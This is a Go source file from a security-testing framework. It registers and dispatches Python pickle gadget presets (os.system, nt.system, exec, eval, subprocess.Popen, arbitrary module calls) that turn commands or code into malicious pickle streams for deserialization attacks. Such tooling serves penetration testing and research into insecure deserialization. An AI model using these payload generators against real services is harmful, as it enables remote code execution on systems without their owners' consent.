package pickle

import (
	"fmt"
	"strings"

	"github.com/yaklang/yaklang/common/gadget"
)

// Canonical gadget names. Lookup is forgiving: gadget.NormalizeName
// strips separators and lowercases, so "os.system", "os_system" and
// "CreateOSSystem" all resolve to the "ossystem" preset.
const (
	gadgetOSSystem  = "ossystem"
	gadgetNTSystem  = "ntsystem"
	gadgetExec      = "exec"
	gadgetEval      = "eval"
	gadgetPopen     = "subprocess.popen"
	gadgetCustom    = "custom"
	providerLang    = "python"
	providerAlias   = "pickle"
	customArgsField = "args"
)

// providerSpecs is the single source of truth for the registered
// presets. Adding a preset here is enough to make it discoverable via
// List/Get and the CLI; Generate below still has to implement it.
var providerSpecs = []gadget.ChainSpec{
	{
		Name:    gadgetOSSystem,
		Aliases: []string{"os.system", "os_system", "CreateOSSystem"},
		Family:  "Command Execution",
		Desc:    "posix.system(command) via GLOBAL + REDUCE",
		Params: []gadget.ParamSpec{
			{Name: "cmd", Desc: "OS command", Kind: gadget.ParamString, Required: true},
		},
	},
	{
		Name:    gadgetNTSystem,
		Aliases: []string{"nt.system", "nt_system", "CreateNTSystem"},
		Family:  "Command Execution",
		Desc:    "nt.system(command) via GLOBAL + REDUCE",
		Params: []gadget.ParamSpec{
			{Name: "cmd", Desc: "OS command", Kind: gadget.ParamString, Required: true},
		},
	},
	{
		Name:    gadgetExec,
		Aliases: []string{"builtins.exec", "CreateExec"},
		Family:  "Code Execution",
		Desc:    "builtins.exec(code)",
		Params: []gadget.ParamSpec{
			{Name: "code", Desc: "Python statements", Kind: gadget.ParamString, Required: true},
		},
	},
	{
		Name:    gadgetEval,
		Aliases: []string{"builtins.eval", "CreateEval"},
		Family:  "Code Execution",
		Desc:    "builtins.eval(expression)",
		Params: []gadget.ParamSpec{
			{Name: "code", Desc: "Python expression", Kind: gadget.ParamString, Required: true},
		},
	},
	{
		Name:    gadgetPopen,
		Aliases: []string{"subprocess.Popen", "subprocess_popen", "CreateSubprocessPopen"},
		Family:  "Command Execution",
		Desc:    "subprocess.Popen(argv) with argv as a list of strings",
		Params: []gadget.ParamSpec{
			{Name: "args", Desc: "Argument vector", Kind: gadget.ParamStrings, Required: true},
		},
	},
	{
		Name:    gadgetCustom,
		Aliases: []string{"call", "customcall"},
		Family:  "Custom Call",
		Desc:    "Call(module, attr, args...) for arbitrary pickle globals",
		Params: []gadget.ParamSpec{
			{Name: "module", Desc: "Module name for GLOBAL", Kind: gadget.ParamString, Required: true},
			{Name: "attr", Desc: "Attribute/callable name for GLOBAL", Kind: gadget.ParamString, Required: true},
			{Name: customArgsField, Desc: "Call arguments (one per --arg / Request.Args entry)", Kind: gadget.ParamStrings, Required: false},
		},
	},
}

// provider implements both gadget.Provider and gadget.Disassembler.
type provider struct {
	specs  []gadget.ChainSpec
	byName map[string]int
}

var (
	_ gadget.Provider     = (*provider)(nil)
	_ gadget.Disassembler = (*provider)(nil)
)

// NewProvider returns the Python/pickle gadget provider. The concrete
// value also implements gadget.Disassembler, so callers that need
// disassembly can type-assert the result.
func NewProvider() gadget.Provider {
	p := &provider{
		specs:  cloneSpecs(providerSpecs),
		byName: make(map[string]int, len(providerSpecs)),
	}
	for i, spec := range p.specs {
		names := append([]string{spec.Name}, spec.Aliases...)
		for _, name := range names {
			normalized := gadget.NormalizeName(name)
			if normalized == "" {
				continue
			}
			if _, exists := p.byName[normalized]; !exists {
				p.byName[normalized] = i
			}
		}
	}

	return p
}

// Lang reports the language namespace owned by this provider.
func (p *provider) Lang() string { return providerLang }

// Aliases reports alternate language namespaces accepted by the CLI.
func (p *provider) Aliases() []string { return []string{providerAlias} }

// List returns the registered presets in stable declaration order. The
// returned slice is a copy; the metadata itself is immutable.
func (p *provider) List() []gadget.ChainSpec {
	return cloneSpecs(p.specs)
}

// Get resolves name (canonical form or alias) to its spec.
func (p *provider) Get(name string) (gadget.ChainSpec, bool) {
	idx, ok := p.byName[gadget.NormalizeName(name)]
	if !ok {
		return gadget.ChainSpec{}, false
	}

	return cloneSpec(p.specs[idx]), true
}

// cloneSpec deep-copies a ChainSpec so callers cannot mutate provider
// state through the returned metadata.
func cloneSpec(spec gadget.ChainSpec) gadget.ChainSpec {
	spec.Aliases = append([]string(nil), spec.Aliases...)
	spec.Params = append([]gadget.ParamSpec(nil), spec.Params...)
	spec.Formatters = append([]string(nil), spec.Formatters...)

	return spec
}

func cloneSpecs(specs []gadget.ChainSpec) []gadget.ChainSpec {
	out := make([]gadget.ChainSpec, len(specs))
	for i, spec := range specs {
		out[i] = cloneSpec(spec)
	}

	return out
}

// Generate builds a complete protocol-2 pickle stream for name.
//
// Parameter priority is intentionally narrow, so a value can never fall
// through to a different code path by accident:
//   - ossystem / ntsystem: Request.Cmd, then Request.Args[0]
//   - exec / eval:         Request.Code, then Request.Args[0]
//   - subprocess.popen:    Request.Args
//   - custom:              Request.Module + Request.Attr + Request.Args
//     (Request.Cmd / Request.Code are ignored)
func (p *provider) Generate(name string, req *gadget.Request) ([]byte, error) {
	spec, ok := p.Get(name)
	if !ok {
		return nil, fmt.Errorf("pickle: unknown gadget %q (available: %s)",
			name, strings.Join(p.names(), ", "))
	}
	if req == nil {
		req = &gadget.Request{}
	}

	switch spec.Name {
	case gadgetOSSystem:
		cmd, err := requiredString(spec.Name, "a command", req.Cmd, req.Args)
		if err != nil {
			return nil, err
		}

		return CreateOSSystem(cmd)
	case gadgetNTSystem:
		cmd, err := requiredString(spec.Name, "a command", req.Cmd, req.Args)
		if err != nil {
			return nil, err
		}

		return CreateNTSystem(cmd)
	case gadgetExec:
		code, err := requiredString(spec.Name, "code", req.Code, req.Args)
		if err != nil {
			return nil, err
		}

		return CreateExec(code)
	case gadgetEval:
		expr, err := requiredString(spec.Name, "an expression", req.Code, req.Args)
		if err != nil {
			return nil, err
		}

		return CreateEval(expr)
	case gadgetPopen:
		if len(req.Args) == 0 {
			return nil, fmt.Errorf("pickle: %s gadget requires at least one argv element (set Request.Args)", spec.Name)
		}

		return CreateSubprocessPopen(req.Args)
	case gadgetCustom:
		return generateCustom(req)
	default:
		return nil, fmt.Errorf("pickle: gadget %q is registered but has no generator", spec.Name)
	}
}

// Disassemble decodes data into human-readable opcode lines.
func (p *provider) Disassemble(data []byte) ([]string, error) {
	ops, err := Disassemble(data)
	if err != nil {
		return nil, err
	}
	lines := make([]string, len(ops))
	for i, op := range ops {
		lines[i] = op.String()
	}

	return lines, nil
}

// requiredString resolves the first non-empty value and reports a
// parameter-specific error when nothing usable was supplied.
func requiredString(gadgetName, field, primary string, fallback []string) (string, error) {
	if primary != "" {
		return primary, nil
	}
	if len(fallback) > 0 && fallback[0] != "" {
		return fallback[0], nil
	}

	return "", fmt.Errorf("pickle: %s gadget requires %s (set Request.Cmd/Request.Code or Request.Args[0])",
		gadgetName, field)
}

// generateCustom implements the generic Call(module, attr, args...)
// entry point. Each element of req.Args is used verbatim as one call
// argument, matching the CLI's repeatable --arg flag.
func generateCustom(req *gadget.Request) ([]byte, error) {
	module := strings.TrimSpace(req.Module)
	attr := strings.TrimSpace(req.Attr)
	if module == "" {
		return nil, fmt.Errorf("pickle: %s gadget requires Request.Module", gadgetCustom)
	}
	if attr == "" {
		return nil, fmt.Errorf("pickle: %s gadget requires Request.Attr", gadgetCustom)
	}
	if err := encodeGlobalName("module", module); err != nil {
		return nil, fmt.Errorf("pickle: %s gadget: %w", gadgetCustom, err)
	}
	if err := encodeGlobalName("attr", attr); err != nil {
		return nil, fmt.Errorf("pickle: %s gadget: %w", gadgetCustom, err)
	}

	rawArgs := req.Args
	args := make([]Fragment, len(rawArgs))
	for i, arg := range rawArgs {
		frag, err := encodeString(fmt.Sprintf("arg[%d]", i), arg)
		if err != nil {
			return nil, fmt.Errorf("pickle: %s gadget: %w", gadgetCustom, err)
		}
		args[i] = frag
	}

	return Dump(Call(module, attr, args...)), nil
}

// names returns the canonical gadget names in declaration order.
func (p *provider) names() []string {
	names := make([]string, len(p.specs))
	for i, spec := range p.specs {
		names[i] = spec.Name
	}

	return names
}
